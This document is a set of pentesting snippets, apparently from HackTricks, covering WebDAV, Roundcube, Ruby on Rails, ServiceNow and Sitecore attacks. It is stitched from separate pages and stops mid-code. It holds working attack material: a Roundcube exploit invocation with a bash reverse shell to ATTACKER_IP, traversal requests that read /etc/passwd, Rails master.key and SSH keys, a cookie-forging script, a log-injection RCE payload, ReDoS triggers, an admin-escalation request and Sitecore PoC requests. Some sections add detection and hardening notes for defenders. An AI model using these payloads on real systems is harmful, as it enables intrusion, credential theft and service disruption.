This makes the remote file look like an **Explorer result** instead of a normal browser download. Operators commonly combine this with: - **RTLO / `U+202E`** - **Double extensions** such as `report.pdf.scr` - **Whitespace padding** before `.exe`/`.scr` - **Fake PDF / Office / browser icons** Similar delivery can use **`.library-ms`** files that point to external UNC/WebDAV locations. For more general document-lure ideas see [Phishing Files & Documents](../../generic-methodologies-and-resources/phishing-methodology/phishing-documents.md), and for the **NTLM-leak** side of `.library-ms` / shortcut abuse see [Places to steal NTLM creds](../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md).

> Source: HackTricks

---

## DavTest

**DAVTest** attempts to upload files with several extensions and checks whether the resulting resources are accessible or executed:

```bash
davtest [-auth user:password] -move -sendbd auto -url http://<IP> # Upload .txt files and try to move them to other extensions davtest [-auth user:password] -sendbd auto -url http://<IP> #Try to upload every extension
```

Output sample: .png>) A successful access test for **`.txt`** or **`.html`** does not mean the server executes those extensions; it only proves that the files are retrievable.

> Source: HackTricks

---

## Discovery and write-capability verification

Start with `OPTIONS`, but treat `Allow`/`Public` headers only as an implementation hint: a method can be advertised but denied to the current principal, hidden from the header yet routed by another component, or permitted only below a particular collection. Nmap's `http-webdav-scan` combines `OPTIONS` with `PROPFIND` and may also expose internal names returned in DAV XML.

```bash
nmap -p80,443 --script http-webdav-scan \ --script-args http-webdav-scan.path='/dav/' <target> curl -isku 'user:password' -X OPTIONS 'https://target.example/dav/' curl -isku 'user:password' -X PROPFIND -H 'Depth: 0' \ -H 'Content-Type: application/xml' --data '<?xml version="1.0"?><propfind xmlns="DAV:"><prop><resourcetype/><getcontenttype/><getetag/></prop></propfind>' \ 'https://target.example/dav/' curl -isku 'user:password' -X PROPFIND -H 'Depth: 1' \ 'https://target.example/dav/'
```

`Depth: 0` fingerprints one resource and `Depth: 1` enumerates its immediate children; a successful response is normally `207 Multi-Status`, so parse the per-resource `<status>` elements rather than relying only on the outer status. Avoid `Depth: infinity` on production trees because recursive traversal can be expensive. …

> Source: HackTricks

---

## IIS5/6 WebDav Vulnerability

Historical IIS 5/6 deployments could combine WebDAV extension filtering with wildcard ASP mappings in a way that rejected a direct `.asp` upload but treated a name such as `.asp;.txt` as executable ASP. This depends on obsolete IIS/script-map configuration and should not be expected on current IIS. In a vulnerable lab, upload the payload as `.txt`, then copy or move it to an `.asp;.txt` name and request that resource. Some clients may report the MOVE as failed even though the destination was created, so verify with `PROPFIND` or a subsequent GET rather than trusting one status display. .png>)

> Source: HackTricks

---

## Post credentials

After obtaining authorized host access to an Apache WebDAV server, inspect its enabled virtual-host configuration. A common path is:\ _**/etc/apache2/sites-enabled/000-default**_ Inside it you could find something like:

```
ServerAdmin webmaster@localhost Alias /webdav /var/www/webdav <Directory /var/www/webdav> DAV On AuthType Digest AuthName "webdav" AuthUserFile /etc/apache2/users.password Require valid-user
```

The `AuthUserFile` directive identifies the password file used for this directory:

```
/etc/apache2/users.password
```

Such files contain usernames and password verifiers, not plaintext passwords. Preserve permissions and crack or modify them only within the engagement scope. With authorization, you can audit a verifier or add/update an account:

```bash
htpasswd /etc/apache2/users.password <USERNAME> #You will be prompted for the password
```

To check if the new credentials are working you can do:

```bash
wget --user <USERNAME> --ask-password http://domain/path/to/webdav/ -O - -q
```

> Source: HackTricks

---

## Verb-specific path normalization and authorization

WebDAV expands one endpoint into several filesystem operations, so test canonicalization and authorization **per verb**, not only with `GET`. Compare slash, backslash, encoded separator, duplicate separator, and dot-segment handling with a client that preserves the request target (for example, `curl --path-as-is`). Keep probes inside a sacrificial collection until the behavior is understood. A useful case study is the PaperCut WebDAV chain disclosed in 2024: a third-party servlet sanitized forward slashes, while Jetty passed backslashes and Windows interpreted them as separators. The mismatch made traversed `PROPFIND`, `PUT`, and `DELETE` operations possible even though a separate filter blocked `GET`. This illustrates why a GET-only security filter does not protect a DAV namespace.

```bash
# Compare responses; substitute a harmless in-scope collection and marker. base='https://target.example/dav'; auth='user:password' curl --path-as-is -isku "$auth" -X PROPFIND -H 'Depth: 0' "$base/a/../probe" curl --path-as-is -isku "$auth" -X PROPFIND -H 'Depth: 0' "$base/a%5c..%5cprobe" curl --path-as-is -isku "$auth" -X PROPFIND -H 'Depth: 0' "$base/a\\..\\probe"
```

`COPY` and `MOVE` have …

> Source: HackTricks

---

## Python-specific execution probe

When an input appears to be evaluated as a Python expression, a harmless call to `str()` can help confirm that the result is being executed rather than reflected verbatim. Adapt the surrounding quotes to the injection context:

```python
"+str(True)+" # If True is printed, the expression was evaluated.
```

Do not treat this probe alone as proof that arbitrary statements or operating-system commands can run; the sink may expose only a restricted expression language.

> Source: HackTricks

---

## Authenticated RCE via PHP object deserialization (CVE-2025-49113)

Affected versions (per vendor/NVD): - Versions before 1.5.10 - 1.6.x before 1.6.11 Bug summary - The _from parameter in program/actions/settings/upload.php is not validated, enabling injection of attacker‑controlled data that Roundcube later unserializes, leading to gadget chain execution and remote code execution in the web context (post‑auth). Quick exploitation - Requirements: valid Roundcube credentials and a reachable UI URL (e.g., http://mail.target.tld) - Public PoC automates session handling, gadget crafting and upload flow

```bash
git clone https://github.com/hakaioffsec/CVE-2025-49113-exploit.git php CVE-2025-49113.php http://mail.target.tld USER PASS CMD # examples php CVE-2025-49113.php http://mail.target.tld user 'pass' "id" # blind timing proof time php CVE-2025-49113.php http://mail.target.tld user 'pass' "sleep 5" # reverse shell nc -nvlp 443 php CVE-2025-49113.php http://mail.target.tld user 'pass' \ "bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1'"
```

Notes - Output is often blind; use sleep N to validate RCE - The resulting process inherits the account and confinement of the PHP/web worker; determine the actual identity rather than assuming `www-data`. …

> Source: HackTricks

---

## Mail-delivered XSS and persistent browser compromise

Roundcube displays attacker-controlled MIME and HTML inside an authenticated webmail origin. Therefore, test the complete rendering pipeline. Sanitizing the original HTML is not sufficient if a later transformation can make it dangerous again.

> Source: HackTricks

---

## Browser session to server compromise

Do not stop after proving `alert(1)`. JavaScript in the Roundcube origin can read messages and contacts. It can send mail, access CSRF tokens and observe credentials entered into the UI. In a 2026 intrusion chain, a malicious message exploited the desanitization bug to load an in-browser stealer. The stealer escaped the message frame through DOM traversal. It collected credentials, cookies and two-factor authentication material. It then reused the victim's authenticated session and CSRF token to trigger the PHP deserialization RCE described below. The same campaign wrote a PHP web shell under `plugins/newmail_notifier/mail_preview.php`. It copied timestamps from a legitimate plugin. It also used deferred triggers such as tab changes, mouse exit and logout to retry exploitation. The malware removed sessions to reduce evidence. During incident review, check writable plugin directories and compare files against the deployed package. Correlate unexpected outbound browser requests with settings-upload requests.

> Source: HackTricks

---

## Modern configuration and plugin attack surface

Recent fixes show that the attack surface is wider than the core mail viewer. After filesystem access, map the active configuration before choosing tests. These commands help locate optional plugins, external command templates and session backends.

```bash
cd /var/www/html/roundcube rg -n "plugins|virtuser_query|markasjunk|managesieve|modoboa|session" config/ plugins/
```

The issues below were fixed across recent 1.6 and 1.7 releases. Use them as high-value test boundaries. Validate the actual vendor or distribution patch level rather than checking only the displayed version. - **Pre-authentication identity and session logic:** `virtuser_query` has processed login-controlled values before authentication. Redis and memcache session handling has also exposed file-operation primitives. Test escaping with the real database mode and check whether an unauthenticated client can influence server-side session fields. - **Command and code bridges:** LDAP `autovalues` and the `markasjunk` `cmd_learn` driver can connect user-controlled data to evaluation or shell execution. Inspect the configured command, placeholder quoting and the web worker's filesystem permissions. - **Protocol framing:** …

> Source: HackTricks

---

## Roundcube — Overview

Roundcube is a PHP webmail client commonly exposed on HTTP(S) vhosts (e.g., mail.example.tld). Useful fingerprints: - HTML source often leaks `rcversion` (for example, `rcmail.env.rcversion`) - Default app path in containers/VMs: `/var/www/html/roundcube` - Main config: `config/config.inc.php`

```bash
curl -sk https://mail.example.tld/ | grep -Eio 'roundcube|rcversion[^,;<]+'
```

Roundcube is only the web client. Enumerate the backing [IMAP service](../pentesting-imap.md) separately. Also identify the exact package build and enabled plugins. A major/minor version alone is not enough because distribution packages often backport security patches.

> Source: HackTricks

---

## Active Storage image transformation → command execution (CVE-2025-24293)

When an application uses Active Storage with `image_processing` + `mini_magick`, and passes untrusted parameters to image transformation methods, Rails versions prior to 7.1.5.2 / 7.2.2.2 / 8.0.2.1 could allow command injection because some transformation methods were mistakenly allowed by default. - A vulnerable pattern looks like:

```erb
<%= image_tag blob.variant(params[:t] => params[:v]) %>
```

where `params[:t]` and/or `params[:v]` are attacker-controlled. - What to try during testing - Identify any endpoints that accept variant/processing options, transformation names, or arbitrary ImageMagick arguments. - Fuzz `params[:t]` and `params[:v]` for suspicious errors or execution side-effects. If you can influence the method name or pass raw arguments that reach MiniMagick, you may get code exec on the image processor host. - If you only have read-access to generated variants, attempt blind exfiltration via crafted ImageMagick operations. - Remediation/detections - If you see Rails < 7.1.5.2 / 7.2.2.2 / 8.0.2.1 with Active Storage + `image_processing` + `mini_magick` and user-controlled transformations, consider it exploitable. Recommend upgrading and enforcing strict allowlists …

> Source: HackTricks

---

## CGI cookie parsing / escapeElement ReDoS (CVE-2025-27219 & CVE-2025-27220)

Apps using the `cgi` gem (default in many Rack stacks) can be frozen with a single malicious header: - `CGI::Cookie.parse` was super-linear; huge cookie strings (thousands of delimiters) trigger O(N²) behavior. - `CGI::Util#escapeElement` regex allowed ReDoS on HTML escaping. Both issues are fixed in `cgi` 0.3.5.1 / 0.3.7 / 0.4.2. For pentests, drop a massive `Cookie:` header or feed untrusted HTML to helper code and watch for worker lockup. Combine with keep-alive to amplify.

> Source: HackTricks

---

## Camaleon CMS admin panel → MinIO / S3 pivot

If Rails/CMS admin access exposes **filesystem/storage settings**, treat it as a credential-recovery surface. In Camaleon deployments using S3-compatible storage, the admin UI may reveal: - endpoint URL - access key / secret key - region - bucket names With those values, enumerate the object store directly:

```bash
aws configure --profile target aws configure set endpoint_url http://target:54321 --profile target AWS_PROFILE=target aws s3 ls AWS_PROFILE=target aws s3 ls s3://internal/
```

S3-compatible backends such as **MinIO** are easy to fingerprint from XML error responses and `x-amz-*` / `Server: MinIO` headers. Once valid credentials are recovered, check buckets for dotfiles, SSH keys, app source, backups, and deployment secrets.

> Source: HackTricks

---

## Camaleon private-media download path traversal on S3/AWS backends

Camaleon's private-media download flow has had traversal issues where the controller prepends a fixed prefix and forwards attacker-controlled input to the uploader backend:

```ruby
file = cama_uploader.fetch_file("private/#{params[:file]}") send_file file, disposition: 'inline'
```

If the configured uploader backend does **not** canonicalize and validate the resulting path, any authenticated user may read arbitrary files with traversal sequences:

```bash
curl -s 'http://target/admin/media/download_private_file?file=../../../etc/passwd' -b cookie.jar curl -s 'http://target/admin/media/download_private_file?file=../../../config/master.key' -b cookie.jar curl -s 'http://target/admin/media/download_private_file?file=../../../home/app/.ssh/id_ed25519' -b cookie.jar
```

Interesting Rails targets after confirming file read: - `config/master.key` - `config/credentials.yml.enc` - `config/database.yml` - `config/storage.yml` - service files / nginx configs that reveal the runtime user and working directory - SSH material readable by the Rails process user For Camaleon specifically, this bug resurfaced on the AWS/S3 uploader as an **incomplete fix bypass**: the local uploader added path …

> Source: HackTricks

---

## File upload to RCE

As explained in [this article](https://www.offsec.com/blog/cve-2024-46986/), uploading a `.rb` file into sensitive directories such as `config/initializers/` can lead to remote code execution (RCE) in Ruby on Rails applications. Tips: - Other boot/eager-load locations executed at application start are also risky when writable (`config/initializers/` is the classic example). If an arbitrary file upload lands under `config/` and is later evaluated or required, it may produce RCE at boot. - Look for dev/staging builds that copy user-controlled files into the container image where Rails will load them on boot.

> Source: HackTricks

---

## Forging Rails signed IDs / SGIDs when `secret_key_base` is leaked

Beyond cookies, Rails also uses `ActiveSupport::MessageVerifier` for attacker-relevant tokens such as `record.signed_id`, `ActiveStorage::Blob#signed_id`, and Signed Global IDs (`to_sgid`). If `secret_key_base` leaks, every endpoint that later calls `find_signed`, `find_signed!`, `GlobalID::Locator.locate_signed`, or `ActiveStorage::Blob.find_signed!` becomes interesting. Most real-world impact starts as an IDOR/authz bug (swapping the referenced object), and only becomes RCE if the located object is later passed into an unsafe sink. What to hunt for: - Params or hidden fields named `signed_id`, `sgid`, `attachable_sgid`, `blob_signed_id`, `signed_blob_id`, `record_gid`, etc. - Direct-upload and Action Text/Trix flows where the browser submits blob references before the final form submission. - Source patterns such as:

```bash
rg -n "find_signed!?\(|locate_signed\(|signed_id\(|to_sgid\(|purpose:|for:" app config lib
```

- Exact verifier scopes/purposes like:

```ruby
User.find_signed(token, purpose: :password_reset) ActiveStorage::Blob.find_signed!(token, purpose: :blob_id) GlobalID::Locator.locate_signed(token, for: 'sharing')
```

Useful notes during exploitation: - …

> Source: HackTricks

---

## Forging/decrypting Rails cookies when `secret_key_base` is leaked

Rails encrypts and signs cookies using keys derived from `secret_key_base`. If that value leaks (e.g., in a repo, logs, or misconfigured credentials), you can usually decrypt, modify, and re-encrypt cookies. This often leads to authz bypass if the app stores roles, user IDs, or feature flags in cookies. If you only have an authenticated file-read primitive, try to recover `config/master.key` first and then decrypt `config/credentials.yml.enc` to extract `secret_key_base`. In many apps this is the shortest path from LFI/path traversal to cookie decryption and session forgery. Minimal Ruby to decrypt and re-encrypt modern cookies (AES-256-GCM, default in recent Rails): Ruby to decrypt/forge cookies ```ruby require 'cgi' require 'json' require 'active_support' require 'active_support/message_encryptor' require 'active_support/key_generator' secret_key_base = ENV.fetch('SECRET_KEY_BASE_LEAKED') raw_cookie = CGI.unescape(ARGV[0]) salt = 'authenticated encrypted cookie' cipher = 'aes-256-gcm' key_len = ActiveSupport::MessageEncryptor.key_len(cipher) secret = ActiveSupport::KeyGenerator.new(secret_key_base, iterations: 1000).generate_key(salt, key_len) enc = …
```

> Source: HackTricks

---

## Log Injection → RCE via Ruby `load` and `Pathname.cleanpath` smuggling

When an app (often a simple Rack/Sinatra/Rails endpoint) both: - logs a user-controlled string verbatim, and - later `load`s a file whose path is derived from that same string (after `Pathname#cleanpath`), You can often achieve remote code execution by poisoning the log and then coercing the app to `load` the log file. Key primitives: - Ruby `load` evaluates the target file content as Ruby regardless of file extension. Any readable text file whose contents parse as Ruby will be executed. - `Pathname#cleanpath` collapses `.` and `..` segments without hitting the filesystem, enabling path smuggling: attacker-controlled junk can be prepended for logging while the cleaned path still resolves to the intended file to execute (e.g., `../logs/error.log`).

> Source: HackTricks

---

## Minimal vulnerable pattern

```ruby
require 'logger' require 'pathname' logger = Logger.new('logs/error.log') param = CGI.unescape(params[:script]) path_obj = Pathname.new(param) logger.info("Running backup script #{param}") # Raw log of user input load "scripts/#{path_obj.cleanpath}" # Executes file after cleanpath
```

> Source: HackTricks

---

## Real-world poison source: `Rack::CommonLogger` (CVE-2025-25184)

Before `rack` 2.2.11 / 3.0.12 / 3.1.10, `Rack::CommonLogger` could write attacker-controlled newlines from `env['REMOTE_USER']` into the access log. In practice this matters when the target uses `Rack::Auth::Basic` or otherwise copies a user-controlled identifier into `REMOTE_USER`, and usernames are allowed to contain CR/LF or other log-breaking bytes. This is usually *just* log poisoning, but it becomes much more interesting when chained with the `load`-the-log pattern below, log processors that parse/execute content, or admin workflows that inspect logs in vulnerable terminals. Quick checks: - Register or authenticate with a username containing `\r\nFAKELOG` and hit an endpoint that is known to be logged by Rack middleware. - Review access logs (or visible downstream effects) for split lines, forged entries, or parser crashes. - If you already found a later sink such as `load ../logs/error.log`, `eval File.read(...)`, or a custom job that replays log content, `CommonLogger` gives you a realistic way to plant the payload.

> Source: HackTricks

---

## Smuggling a single string that both logs code and resolves to the log path

We want one attacker-controlled string that: - when logged raw, contains our Ruby payload, and - when passed through `Pathname.new(<input>).cleanpath`, resolves to `../logs/error.log` so the subsequent `load` executes the just-poisoned log file. `Pathname#cleanpath` ignores schemes and collapses traversal components, so the following works:

```ruby
require 'pathname' p = Pathname.new("\n][0]=1;system(\"touch /tmp/pwned\")#://../../../../logs/error.log") puts p.cleanpath # => ../logs/error.log
```

- The `#` before `://` ensures Ruby ignores the tail when the log is executed, while `cleanpath` still reduces the suffix to `../logs/error.log`. - The leading newline breaks out of the INFO line; `]` closes the dangling bracket; `][0]=1` satisfies the parser.

> Source: HackTricks

---

## Why the log can contain valid Ruby

`Logger` writes prefix lines like:

```
I, [9/2/2025 #209384] INFO -- : Running backup script <USER_INPUT>
```

In Ruby, `#` starts a comment and `9/2/2025` is just arithmetic. To inject valid Ruby code you need to: - Begin your payload on a new line so it is not commented out by the `#` in the INFO line; send a leading newline (`\n` or `%0A`). - Close the dangling `[` introduced by the INFO line. A common trick is to start with `]` and optionally make the parser happy with `][0]=1`. - Then place arbitrary Ruby (e.g., `system(...)`). Example of what will end up in the log after one request with a crafted param:

```
I, [9/2/2025 #209384] INFO -- : Running backup script ][0]=1;system("touch /tmp/pwned")#://../../../../logs/error.log
```

> Source: HackTricks

---

## REXML XML parser ReDoS (CVE-2024-49761)

The REXML gem < 3.3.9 (Ruby 3.1 and earlier) catastrophically backtracks when parsing hex numeric character references containing long digit runs (e.g., `&#1111111111111x41;`). Any XML processed by REXML or libraries that wrap it (SOAP/XML API clients, SAML, SVG uploads) can be abused for CPU exhaustion. Minimal trigger against a Rails endpoint that parses XML:

```bash
curl -X POST http://target/xml -H 'Content-Type: application/xml' \ --data '<?xml version="1.0"?><r>&#11111111111111111111111111x41;</r>'
```

If the process stays busy for seconds and worker CPU spikes, it is likely vulnerable. Attack is low bandwidth and affects background jobs that ingest XML as well.

> Source: HackTricks

---

## Rack `Content-Type` parsing ReDoS (CVE-2024-25126)

Rack versions before `3.0.9.1` and `2.2.8.1` spent quadratic time splitting crafted `Content-Type` headers. A header containing tens of thousands of leading spaces can occupy a Puma/Unicorn worker and cause denial of service or request-queue starvation. - Quick PoC (will hang one worker):

```bash
python - <<'PY' import requests h = {'Content-Type': (' ' * 50_000) + 'a,'} requests.post('http://target/', data='x', headers=h) PY
```

- The vulnerable parser can be reached through many Rack-based stacks, including Rails, Sinatra, Hanami, and Grape, subject to proxy/header-size limits in frontends such as nginx or HAProxy. Use a controlled environment or a single low-impact request during authorized testing. - The fix makes parsing linear. Look for `rack` versions below `3.0.9.1` or `2.2.8.1`; do not assume a WAF blocks the syntactically valid header.

> Source: HackTricks

---

## Rack::Static LFI / path traversal (CVE-2025-27610)

If the target stack uses Rack middleware directly or via frameworks, versions of `rack` prior to 2.2.13, 3.0.14, and 3.1.12 allow Local File Inclusion via `Rack::Static` when `:root` is unset/misconfigured. Encoded traversal in `PATH_INFO` can expose files under the process working directory or an unexpected root. - Hunt for apps that mount `Rack::Static` in `config.ru` or middleware stacks. Try encoded traversals against static paths, for example:

```text
GET /assets/%2e%2e/%2e%2e/config/database.yml GET /favicon.ico/..%2f..%2f.env
```

Adjust the prefix to match configured `urls:`. If the app responds with file contents, you likely have LFI to anything under the resolved `:root`. - Mitigation: upgrade Rack; ensure `:root` only points to a directory of public files and is explicitly set.

> Source: HackTricks

---

## Rails nested mass assignment via `permit!` on a sub-object

A common Rails footgun is calling `update()` on a nested parameter object after `permit!`, for example:

```ruby
def updated_ajax @user.update(params.require(:password).permit!) end
```

If the route is supposed to only accept `password[password]` and `password[password_confirmation]`, an attacker can often add privileged attributes under the **same prefix**:

```http
POST /admin/users/5/updated_ajax HTTP/1.1 Content-Type: application/x-www-form-urlencoded _method=patch&password[password]=NewPass123!&password[password_confirmation]=NewPass123!&password[role]=admin
```

Because `permit!` marks every nested key as permitted, `update()` applies all attacker-controlled fields (`role`, `is_admin`, `status`, `user_group_id`, `owner_id`, etc.). During testing: - Find self-service update endpoints that accept nested params such as `user[...]`, `profile[...]`, `password[...]`, `account[...]`. - Check whether the controller passes that entire object into `update`, `update_attributes`, or similar. - Replay the legitimate request and append privileged attributes under the same nested key. This is still **mass assignment**, but in Rails apps it often hides in “safe-looking” strong-parameter code …

> Source: HackTricks

---

## See also (Ruby/Rails-specific vulns)

- Ruby deserialization and class pollution: - Template injection in Ruby engines (ERB/Haml/Slim, etc.):

> Source: HackTricks

---

## Abuse `widget-simple-list` as a table oracle

If `widget-simple-list` is public, it can become a **generic table-query primitive**. The attacker supplies a table (`t`) and optionally a display field (`f`), while the widget queries backend records with the permissions of the anonymous session.

```http
POST /api/now/sp/widget/widget-simple-list?t=incident&f=number HTTP/1.1 Host: target.service-now.com X-UserToken: <public_g_ck> Cookie: JSESSIONID=<public_session> Content-Type: application/json
```

Use curated and environment-specific table/field pairs such as: - `sys_user.email` - `incident.number` - `kb_knowledge.short_description` - `cmn_department.name` - `oauth_entity.name` If `display_value` is `null` but the widget still reports a positive count, treat it as a signal that the **table is reachable** and the chosen field is the wrong one or field-level ACLs differ.

> Source: HackTricks

---

## Bootstrap an unauthenticated session

ServiceNow commonly issues a usable **anonymous session** before authentication. Request `/login.do`, keep the cookies (for example `JSESSIONID`), and extract the `g_ck` value used as `X-UserToken`. Reuse that anonymous session for every probe. If `/login.do` immediately redirects to SSO/IdP, anonymous bootstrapping may fail, but still inspect the redirect flow (`oauth_redirect.do`) in Burp because some deployments still leak a usable cookie/token pair there.

> Source: HackTricks

---

## Count-only responses are blind inference oracles

If ServiceNow refuses to return rows but still reveals **how many records matched** attacker-controlled filters, you have a **count oracle**, not a clean denial. Vary `filterText`, prefixes, or boolean predicates and compare counts to infer protected data incrementally. Treat this as **blind data inference**, not direct row disclosure. Report the oracle separately from full record exposure.

> Source: HackTricks

---

## Detection / validation notes

From a defender or purple-team perspective, review logs for: - Anonymous requests to `/api/now/sp/widget/*` - Anonymous requests to `/api/now/table/*` - Systematic variation of `t`, `f`, table names, field names, or `filterText` - Public access to `/stats.do` When validating impact, prefer **bounded evidence**: keep the total count, a minimal sample, and a reproducible request instead of bulk-exporting every accessible row.

> Source: HackTricks

---

## Quick notes

Useful paths during recon: - `/login.do` - `/api/now/sp/widget/<widget_id>` - `/api/now/table/<table_name>` - `/stats.do` The important ServiceNow mistake is often **not a single CVE**, but **public or weak ACLs** reached through a widget or API. Test **widgets** and the **Table REST API** as distinct request paths, while remembering that both ultimately depend on the effective roles plus applicable table, field, and endpoint controls.

> Source: HackTricks

---

## Test the Table REST API separately

Widget server scripts and the Table REST API are different access paths and can produce different outcomes. A target may block one widget but still expose rows through `/api/now/table/*`; ServiceNow documents that the Table API caller must have sufficient roles for the requested data.

```bash
curl -s 'https://target.service-now.com/api/now/table/sys_user?sysparm_limit=1' \ -H 'X-UserToken: <public_g_ck>' \ -H 'Cookie: JSESSIONID=<public_session>'
```

Prioritize high-value tables such as `sys_user`, `incident`, `kb_knowledge`, `sc_cat_item`, `cmn_department`, `cmdb_ci`, and `oauth_entity`.

> Source: HackTricks

---

## Treat Service Portal widgets as backend APIs

A public widget is also a **JSON API**. Service Portal widgets can contain both client-side and server-side logic, so call the exposed endpoint directly instead of assessing only the portal UI.

```http
POST /api/now/sp/widget/WIDGET_ID HTTP/1.1 Host: target.service-now.com X-UserToken: <public_g_ck> Cookie: JSESSIONID=<public_session> Content-Type: application/json {"payload":{"start":0,"end":1}}
```

Interesting built-in widgets to probe: - `ticket-attachments` - `kb-article-page` - `kb-search` - `kb-category-list` - `sc-category` - `widget-simple-list` Don't stop at defaults. Mature instances often contain **custom widgets** with organization-specific ACL assumptions, so enumerate installed widget IDs and test them with the same anonymous session.

> Source: HackTricks

---

## `snowpick`

[`snowpick`](https://github.com/BishopFox/snowpick) automates the anonymous-session bootstrap, widget discovery, `widget-simple-list` table enumeration, and optional Table REST API probing.

```bash
go install github.com/BishopFox/snowpick@latest snowpick -target target.service-now.com snowpick -target target.service-now.com -table-api snowpick -target target.service-now.com -discover -discover-limit 200 snowpick -targets hosts.txt -concurrency 5 -proxy http://127.0.0.1:8080 -rate 200ms
```

Useful behaviors: - Distinguishes **`exposed`** rows from **`count_oracle`** findings - Preserves **bounded evidence** (`record_count`, small samples, reproducible request details) - Flags public `/stats.do` access - Supports JSON output for triage and replay

> Source: HackTricks

---

## Sitecore Experience Platform (XP) – Pre‑auth HTML Cache Poisoning to Post‑auth RCE

This page summarizes a practical attack chain tested against Sitecore XP 10.4.1. It pivots from a pre-auth XAML handler to HTML cache poisoning and, through an authenticated UI flow, to RCE through `BinaryFormatter` deserialization. The underlying primitives can guide testing of similar Sitecore components, but use Sitecore's advisories to determine exposure for a specific product and release; exact handlers, control IDs, permissions, and cache keys can differ between deployments. - Research target: Sitecore XP 10.4.1 rev. 011628 - Vendor fixes: KB1003667 and KB1003734 (June/July 2025). The related CVE records cover different product/version ranges, so assess CVE-2025-53691, CVE-2025-53693, and CVE-2025-53694 separately. See also:

> Source: HackTricks

---

## Detection

- Pre‑auth XAML: requests to `/-/xaml/Sitecore.Shell.Xaml.WebControl` with `__ISEVENT=1`, suspicious `__SOURCE` and `__PARAMETERS=AddToCache(...)`. - ItemService probing: spikes of `/sitecore/api/ssc` wildcard queries, large `TotalCount` with empty `Results`. - Deserialization attempts: `EditHtml.aspx` followed by `FixHtml.aspx?hdl=...` and unusually large base64 in HTML fields.

> Source: HackTricks

---

## Enumerating cacheable items and “vary by” dimensions

If the ItemService is (mis)exposed anonymously, you can enumerate cacheable components to derive exact keys. Quick probe:

```
GET /sitecore/api/ssc/item // 404 Sitecore error body → exposed (anonymous) // 403 → blocked/auth required
```

List cacheable items and flags:

```
GET /sitecore/api/ssc/item/search?term=layouts&fields=&page=0&pagesize=100
```

Look for fields like Path, Cacheable, VaryByDevice, VaryByLogin, ClearOnIndexUpdate. Device names can be enumerated via:

```
GET /sitecore/api/ssc/item/search?term=_templatename:Device&fields=ItemName&page=0&pagesize=100
```

> Source: HackTricks

---

## Side‑channel enumeration under restricted identities (CVE-2025-53694)

Even when ItemService impersonates a limited account (e.g., ServicesAPI) and returns an empty Results array, TotalCount may still reflect pre‑ACL Solr hits. You can brute‑force item groups/ids with wildcards and watch TotalCount converge to map internal content and devices:

```
GET /sitecore/api/ssc/item/search?term=%2B_templatename:Device;%2B_group:a*&fields=&page=0&pagesize=100&includeStandardTemplateFields=true → "TotalCount": 3 GET /...term=%2B_templatename:Device;%2B_group:aa* → "TotalCount": 2 GET /...term=%2B_templatename:Device;%2B_group:aa30d078ed1c47dd88ccef0b455a4cc1* → narrow to a specific item
```

> Source: HackTricks

---

## Hardening

- Apply the Sitecore fixes that match the deployed product and version. Where compatibility permits, gate or disable unnecessary pre-auth XAML handlers, validate dispatched methods and parameters strictly, and monitor and rate-limit `/-/xaml/` requests without disrupting legitimate editing workflows. - Remove/replace BinaryFormatter; restrict access to convertToRuntimeHtml or enforce strong server‑side validation of HTML editing flows. - Lock down `/sitecore/api/ssc` to loopback or authenticated roles; avoid impersonation patterns that leak `TotalCount`‑based side channels. - Enforce MFA/least privilege for Content Editor users; review CSP to reduce JS steering impact from cache poisoning.

> Source: HackTricks

---

## Post‑auth RCE: BinaryFormatter sink in convertToRuntimeHtml (CVE-2025-53691)

Sink: ```csharp // Sitecore.Convert byte[] b = Convert.FromBase64String(data); return new BinaryFormatter().Deserialize(new MemoryStream(b)); ``` Reachable via the convertToRuntimeHtml pipeline step ConvertWebControls, which looks for an element with id {iframeId}_inner and base64 decodes + deserializes it, then injects the resulting string into the HTML: ```csharp HtmlNode inner = doc.SelectSingleNode("//*[@id='"+id+"_inner']"); string text2 = inner?.GetAttributeValue("value", ""); if (text2.Length > 0) htmlNode2.InnerHtml = StringUtil.GetString(Sitecore.Convert.Base64ToObject(text2) as string); ``` Trigger (authenticated, Content Editor rights). The FixHtml dialog calls convertToRuntimeHtml. End‑to‑end without UI clicks: ``` // 1) Start Content Editor GET /sitecore/shell/Applications/Content%20Editor.aspx // 2) Load malicious HTML into EditHtml session (XAML event) POST /sitecore/shell/-/xaml/Sitecore.Shell.Applications.ContentEditor.Dialogs.EditHtml.aspx Content-Type: application/x-www-form-urlencoded __PARAMETERS=edithtml:fix&...&ctl00$ctl00$ctl05$Html= <html> <iframe id="test" src="poc" value="poc"></iframe> <test id="test_inner" value="BASE64_GADGET"></test> </html> // 3) …
```

> Source: HackTricks

---

## Pre‑auth primitive: XAML Ajax reflection → HtmlCache write

The entry point is the pre-auth XAML handler registered in `web.config`:

```xml
<add verb="*" path="sitecore_xaml.ashx" type="Sitecore.Web.UI.XamlSharp.Xaml.XamlPageHandlerFactory, Sitecore.Kernel" name="Sitecore.XamlPageRequestHandler" />
```

Accessible via:

```
GET /-/xaml/Sitecore.Shell.Xaml.WebControl
```

The control tree includes AjaxScriptManager which, on event requests, reads attacker‑controlled fields and reflectively invokes methods on targeted controls:

```csharp
// AjaxScriptManager.OnPreRender string clientId = page.Request.Form["__SOURCE"]; // target control string text = page.Request.Form["__PARAMETERS"]; // Method("arg1", "arg2") ... Dispatch(clientId, text); // eventually → DispatchMethod(control, parameters) MethodInfo m = ReflectionUtil.GetMethodFiltered<ProcessorMethodAttribute>(this, e.Method, e.Parameters, true); if (m != null) m.Invoke(this, e.Parameters); // Alternate branch for XML-based controls if (control is XmlControl && AjaxScriptManager.DispatchXmlControl(control, args)) {...}
```

Key observation: the XAML page includes an XmlControl instance (xmlcontrol:GlobalHeader). Sitecore.XmlControls.XmlControl derives from Sitecore.Web.UI.WebControl (a …

> Source: HackTricks

---

## PoC request (CVE-2025-53693)

```
POST /-/xaml/Sitecore.Shell.Xaml.WebControl HTTP/2 Host: target Content-Type: application/x-www-form-urlencoded __PARAMETERS=AddToCache("wat","<html><body>pwn</body></html>")&__SOURCE=ctl00_ctl00_ctl05_ctl03&__ISEVENT=1
```

Notes: - __SOURCE is the clientID of xmlcontrol:GlobalHeader within Sitecore.Shell.Xaml.WebControl (commonly stable like ctl00_ctl00_ctl05_ctl03 as it’s derived from static XAML). - __PARAMETERS format is Method("arg1","arg2").

> Source: HackTricks

---

## What to poison: Cache key construction

Typical HtmlCache key construction used by Sitecore controls:

```csharp
